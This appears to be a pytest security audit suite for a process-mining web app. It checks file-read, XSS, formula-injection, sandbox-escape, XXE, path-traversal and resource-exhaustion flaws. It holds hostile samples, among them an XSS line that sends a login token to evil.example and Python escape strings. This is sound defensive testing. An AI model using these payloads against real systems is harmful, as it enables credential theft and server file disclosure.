"""Files, parsers, exports and the sandboxes (security audit, X-018 to X-027).

The attacker in these tests is the security world's ``outsider``: an analyst
with a project and a log of their own and nothing else, which is exactly what
``/auth/register`` hands to anyone who can reach the UI. The "server file" is a
temp file outside the upload directory that stands in for /proc/self/environ
or /etc/passwd.
"""

from __future__ import annotations

import asyncio
import io
import os
import subprocess
import sys
import time
import uuid
from pathlib import Path

import pytest

from tests.audit.security_harness import CANARY, fresh_client, get_world

SERVER_SECRET = "SECRET_KEY=server-side-secret-0123456789abcdef"


@pytest.fixture
def server_file(tmp_path):
    """A file outside UPLOAD_DIR, the way /proc/self/environ is."""
    p = tmp_path / "environ"
    p.write_text(f"{SERVER_SECRET}\nDATABASE_URL=postgresql://flowminer:pw@db/flowminer\n")
    return p


def _h(world, actor="outsider"):
    return world.actors[actor].headers


# ─── X-018: CSV connector reads any server file ──────────────────────────────


@pytest.mark.xfail(strict=True, reason="X-018: the CSV connector schema reads any file the backend can open")
async def test_x018_csv_connector_reads_server_file(server_file):
    world = await get_world()
    async with fresh_client(world) as c:
        r = await c.post("/api/v1/connectors", headers=_h(world), json={
            "project_id": world.outsider_ids["project_id"], "name": "notes",
            "connector_type": "csv_watch", "config": {"file_path": str(server_file)}})
        leaked = ""
        if r.status_code == 201:
            leaked = (await c.get(f"/api/v1/connectors/{r.json()['id']}/schema", headers=_h(world))).text
    assert SERVER_SECRET not in leaked, f"the schema endpoint returned the server file: {leaked[:200]}"


@pytest.mark.xfail(strict=True, reason="X-018: a CSV connector sync copies a server file into a downloadable log")
async def test_x018_csv_connector_sync_copies_server_file(server_file):
    world = await get_world()
    async with fresh_client(world) as c:
        r = await c.post("/api/v1/connectors", headers=_h(world), json={
            "project_id": world.outsider_ids["project_id"], "name": "notes",
            "connector_type": "csv_watch", "config": {"file_path": str(server_file)}})
        leaked = ""
        if r.status_code == 201:
            sync = await c.post(f"/api/v1/connectors/{r.json()['id']}/sync", headers=_h(world))
            log_id = (sync.json() or {}).get("event_log_id") if sync.status_code < 300 else None
            if log_id:
                leaked = (await c.get(f"/api/v1/event-logs/{log_id}/download", headers=_h(world))).text
            leaked += sync.text
    assert "server-side-secret" not in leaked


# ─── X-019: ETL join_table reads files and URLs ──────────────────────────────


@pytest.mark.xfail(strict=True, reason="X-019: ETL join_table loads any path or URL as the right-hand table")
async def test_x019_etl_join_reads_server_file(server_file):
    world = await get_world()
    first_line = SERVER_SECRET  # read_csv makes the first line the header
    async with fresh_client(world) as c:
        p = await c.post("/api/v1/etl", headers=_h(world), json={
            "project_id": world.outsider_ids["project_id"], "name": "enrich",
            "steps": [{"type": "join_table", "right_source": f"file://{server_file}#.csv",
                       "left_on": ["case:concept:name"], "right_on": [first_line], "how": "outer"}]})
        assert p.status_code == 201, p.text
        run = await c.post(f"/api/v1/etl/{p.json()['id']}/execute", headers=_h(world),
                           params={"event_log_id": world.outsider_ids["event_log_id"]})
        leaked = run.text
        if run.status_code == 200:
            new_log = run.json()["new_event_log_id"]
            dl = await c.get(f"/api/v1/event-logs/{new_log}/download", headers=_h(world))
            leaked += dl.content.decode("latin-1")
    assert "DATABASE_URL=postgresql://flowminer:pw" not in leaked, "the server file came back as log rows"


# ─── X-020: stored XSS in the HTML report ────────────────────────────────────


async def _log_with_activity(world, c, activity: str, name: str) -> str:
    """Upload a CSV with one hostile activity into the outsider's project."""
    import pandas as pd

    csv = pd.DataFrame({
        "case": ["1", "1", "2", "2"],
        "activity": [activity, "B", activity, "B"],
        "timestamp": ["2024-01-01T08:00:00Z", "2024-01-01T09:00:00Z",
                      "2024-01-02T08:00:00Z", "2024-01-02T10:00:00Z"],
        "resource": ["r1", "r2", "r1", "r2"],
    }).to_csv(index=False).encode()
    from app.database import async_session
    from app.models import EventLog
    from app.models.event_log import EventLogStatus

    d = world.upload_dir / world.outsider_ids["project_id"]
    path = d / f"hostile-{uuid.uuid4().hex}.csv"
    path.write_bytes(csv)
    log_id = uuid.uuid4()
    async with async_session() as s:
        s.add(EventLog(id=log_id, project_id=uuid.UUID(world.outsider_ids["project_id"]), name=name,
                       file_path=str(path), case_id_column="case", activity_column="activity",
                       timestamp_column="timestamp", resource_column="resource",
                       status=EventLogStatus.ready, total_cases=2))
        await s.commit()
    return str(log_id)


XSS = '<img src=x onerror="fetch(`//evil.example/?t=`+localStorage.flowminer_token)">'


@pytest.mark.xfail(strict=True, reason="X-020: the HTML report inserts log and activity names unescaped")
async def test_x020_html_report_is_not_escaped():
    world = await get_world()
    async with fresh_client(world) as c:
        log_id = await _log_with_activity(world, c, XSS, "<script>alert(document.domain)</script>.csv")
        r = await c.get(f"/api/v1/mining/report/{log_id}", headers=_h(world))
    assert r.status_code == 200, r.text[:200]
    html = r.json()["html"]
    assert "<img src=x onerror" not in html and "<script>alert" not in html


# ─── X-021: formula injection in exports ─────────────────────────────────────


@pytest.mark.xfail(strict=True, reason="X-021: CSV export keeps cells that start with = + - @")
async def test_x021_csv_export_formula_injection():
    world = await get_world()
    async with fresh_client(world) as c:
        log_id = await _log_with_activity(world, c, '=HYPERLINK("https://evil.example","open")', "f.csv")
        r = await c.get(f"/api/v1/mining/export/{log_id}/csv", headers=_h(world),
                        params={"analysis": "bottlenecks"})
    assert r.status_code == 200, r.text[:200]
    cells = [cell.strip('"') for line in r.text.splitlines()[1:] for cell in line.split(",")]
    assert not any(cell.startswith(("=", "+", "-", "@")) for cell in cells), r.text[:300]


@pytest.mark.xfail(strict=True, reason="X-021: Excel export writes attacker text as live formulas")
async def test_x021_excel_export_formula_injection():
    import openpyxl

    world = await get_world()
    async with fresh_client(world) as c:
        log_id = await _log_with_activity(world, c, '=HYPERLINK("https://evil.example","open")', "f.csv")
        r = await c.get(f"/api/v1/mining/export/{log_id}/excel", headers=_h(world),
                        params={"analysis": "bottlenecks"})
    assert r.status_code == 200, r.text[:200]
    wb = openpyxl.load_workbook(io.BytesIO(r.content))
    formulas = [cell.value for ws in wb for row in ws.iter_rows() for cell in row if cell.data_type == "f"]
    assert not formulas, f"live formulas in the export: {formulas[:2]}"


# ─── X-022: SQL sandbox has no time limit and blocks the event loop ──────────


@pytest.mark.xfail(strict=True, reason="X-022: SQL sandbox queries run on the event loop with no time limit")
async def test_x022_sql_sandbox_blocks_event_loop():
    world = await get_world()
    ticks = 0

    async def heartbeat():
        nonlocal ticks
        while True:
            await asyncio.sleep(0.05)
            ticks += 1

    async with fresh_client(world) as c:
        hb = asyncio.create_task(heartbeat())
        started = time.monotonic()
        r = await c.post("/api/v1/analytics/sql-sandbox", headers=_h(world), json={
            "event_log_id": world.outsider_ids["event_log_id"],
            "query": "SELECT sum((a.range * 31 + b.range) % 7) AS n FROM range(12000) a, range(12000) b"})
        elapsed = time.monotonic() - started
        hb.cancel()
    assert r.status_code == 200, r.text[:200]
    # While the query ran, the event loop should still serve other requests.
    expected = elapsed / 0.05
    assert ticks >= expected * 0.5, f"{ticks} heartbeats in {elapsed:.1f}s (expected ~{expected:.0f})"


async def test_sql_sandbox_cannot_read_server_files(server_file):
    world = await get_world()
    async with fresh_client(world) as c:
        for q in (f"SELECT * FROM read_csv_auto('{server_file}')",
                  f"SELECT * FROM '{server_file}'",
                  f"SELECT * FROM query('SELECT * FROM read_'||'csv(''{server_file}'')')",
                  "SELECT * FROM glob('/etc/*')"):
            r = await c.post("/api/v1/analytics/sql-sandbox", headers=_h(world), json={
                "event_log_id": world.outsider_ids["event_log_id"], "query": q})
            assert "server-side-secret" not in r.text and "passwd" not in r.text, q


async def test_sql_sandbox_cannot_name_another_tenants_staging_file():
    world = await get_world()
    victim = Path(world.upload_dir) / world.ids["project_id"]
    victim_file = next(victim.glob("*.csv"))
    async with fresh_client(world) as c:
        r = await c.post("/api/v1/analytics/sql-sandbox", headers=_h(world), json={
            "event_log_id": world.outsider_ids["event_log_id"], "query": "SELECT * FROM t2",
            "tables": [{"table_name": "t2", "staging_path": str(victim_file)}]})
    assert r.status_code in (403, 404) and CANARY not in r.text


# ─── X-023: expression evaluator resource limits ─────────────────────────────


@pytest.mark.xfail(strict=True, reason="X-023: safe_eval allows huge string and integer results")
def test_x023_safe_eval_allows_memory_blowup():
    import pandas as pd

    from app.services.infra.safe_expression import UnsafeExpressionError, safe_eval

    df = pd.DataFrame({"amount": [1, 2]})
    with pytest.raises(UnsafeExpressionError):
        safe_eval("'a' * 10**8", df)  # 100 MB per call; 10**9 is 1 GB


def test_safe_eval_blocks_classic_escapes():
    import pandas as pd

    from app.services.infra.safe_expression import UnsafeExpressionError, safe_eval

    df = pd.DataFrame({"amount": [1, 2]})
    for payload in ("().__class__.__base__.__subclasses__()", "__import__('os').system('id')",
                    "__builtins__", "amount.__class__", "(lambda: 1)()", "getattr(amount, 'values')",
                    "[c for c in amount]", "abs.__globals__"):
        with pytest.raises((UnsafeExpressionError, SyntaxError, ValueError, NameError)):
            safe_eval(payload, df)


# ─── X-024: a crafted SQLite OCEL never finishes parsing ─────────────────────


@pytest.mark.xfail(strict=True, reason="X-024: OCEL parsing has no time limit; a recursive view hangs the worker")
def test_x024_sqlite_ocel_parse_has_no_time_limit(tmp_path):
    import sqlite3

    bomb = tmp_path / "bomb.sqlite"
    con = sqlite3.connect(bomb)
    con.execute("CREATE VIEW event AS WITH RECURSIVE r(x) AS "
                "(SELECT 1 UNION ALL SELECT x+1 FROM r) SELECT count(*) AS n FROM r")
    con.commit()
    con.close()
    code = ("import sys; from app.services.ocel_store import _read_ocel\n"
            "try:\n    _read_ocel(sys.argv[1])\nexcept Exception:\n    pass\n")
    backend = Path(__file__).resolve().parents[2]
    try:
        subprocess.run([sys.executable, "-c", code, str(bomb)], cwd=backend, timeout=8,
                       env={**os.environ, "PYTHONPATH": str(backend)}, capture_output=True)
    except subprocess.TimeoutExpired:
        pytest.fail("parsing a 4 KB SQLite OCEL was still running after 8 s")


# ─── X-025: raw data despite the project's privacy settings ──────────────────


@pytest.mark.xfail(strict=True, reason="X-025: download and XES export ignore the project privacy settings")
async def test_x025_viewer_downloads_raw_data_despite_privacy_config():
    world = await get_world()
    log_id = world.ids["event_log_id"]
    async with fresh_client(world) as c:
        # Mining output for the viewer is pseudonymised (resources hashed)...
        mined = await c.get(f"/api/v1/mining/social-network/{log_id}", headers=_h(world, "viewer"))
        dl = await c.get(f"/api/v1/event-logs/{log_id}/download", headers=_h(world, "viewer"))
        xes = await c.get(f"/api/v1/event-logs/{log_id}/export/xes", headers=_h(world, "viewer"))
    raw_resource = f"{CANARY}-res-0"
    assert raw_resource not in mined.text, "privacy config not applied to mining (test setup)"
    assert raw_resource not in dl.text and raw_resource not in xes.text, (
        "the viewer got raw resource names the privacy config hides")


# ─── X-026: upload size limits ───────────────────────────────────────────────


@pytest.mark.xfail(strict=True, reason="X-026: OCEL and log-builder uploads skip MAX_UPLOAD_SIZE")
async def test_x026_ocel_and_staging_uploads_ignore_size_limit(monkeypatch):
    from app.config import settings

    world = await get_world()
    monkeypatch.setattr(settings, "MAX_UPLOAD_SIZE", 64)
    body = b"case,activity,timestamp\n" + b"1,A,2024-01-01\n" * 20  # > 64 bytes
    async with fresh_client(world) as c:
        control = await c.post("/api/v1/event-logs/upload", headers=_h(world),
                               data={"project_id": world.outsider_ids["project_id"]},
                               files={"file": ("big.csv", body, "text/csv")})
        staging = await c.post("/api/v1/log-builder/upload-raw", headers=_h(world),
                               files={"file": ("big.csv", body, "text/csv")})
    assert control.status_code == 413, f"control: event-logs/upload answered {control.status_code}"
    assert staging.status_code == 413, f"upload-raw accepted {len(body)} bytes over a 64-byte limit"


# ─── X-027: upload-raw keeps the client's filename ───────────────────────────


@pytest.mark.xfail(strict=True, reason="X-027: upload-raw uses the raw filename; '../' gives a 500 with server paths")
async def test_x027_upload_raw_filename_traversal_errors():
    world = await get_world()
    async with fresh_client(world) as c:
        try:
            r = await c.post("/api/v1/log-builder/upload-raw", headers=_h(world),
                             files={"file": ("../../../../escape.csv", b"a,b\n1,2\n", "text/csv")})
            status, text = r.status_code, r.text
        except Exception as e:  # the test transport re-raises what becomes a 500
            status, text = 500, f"{type(e).__name__}: {e}"
    escaped = list(world.root.glob("escape.csv")) + list(world.upload_dir.glob("escape.csv"))
    assert not escaped, "the file landed outside the staging directory"
    assert status < 500 and str(world.root) not in text, (status, text[:200])


# ─── Parsers (regression, these pass) ────────────────────────────────────────


def test_xes_parser_does_not_resolve_external_entities(tmp_path):
    import pm4py

    secret = tmp_path / "secret.txt"
    secret.write_text("XXE-CANARY")
    xes = tmp_path / "xxe.xes"
    xes.write_text(
        f'<?xml version="1.0"?><!DOCTYPE log [<!ENTITY xxe SYSTEM "file://{secret}">]>'
        '<log xes.version="1.0"><trace><string key="concept:name" value="1"/>'
        '<event><string key="concept:name" value="&xxe;"/>'
        '<date key="time:timestamp" value="2024-01-01T00:00:00"/></event></trace></log>'
    )
    try:
        df = pm4py.read_xes(str(xes))
        assert "XXE-CANARY" not in df.to_csv()
    except Exception as e:  # refusing the document is fine too
        assert "XXE-CANARY" not in str(e)
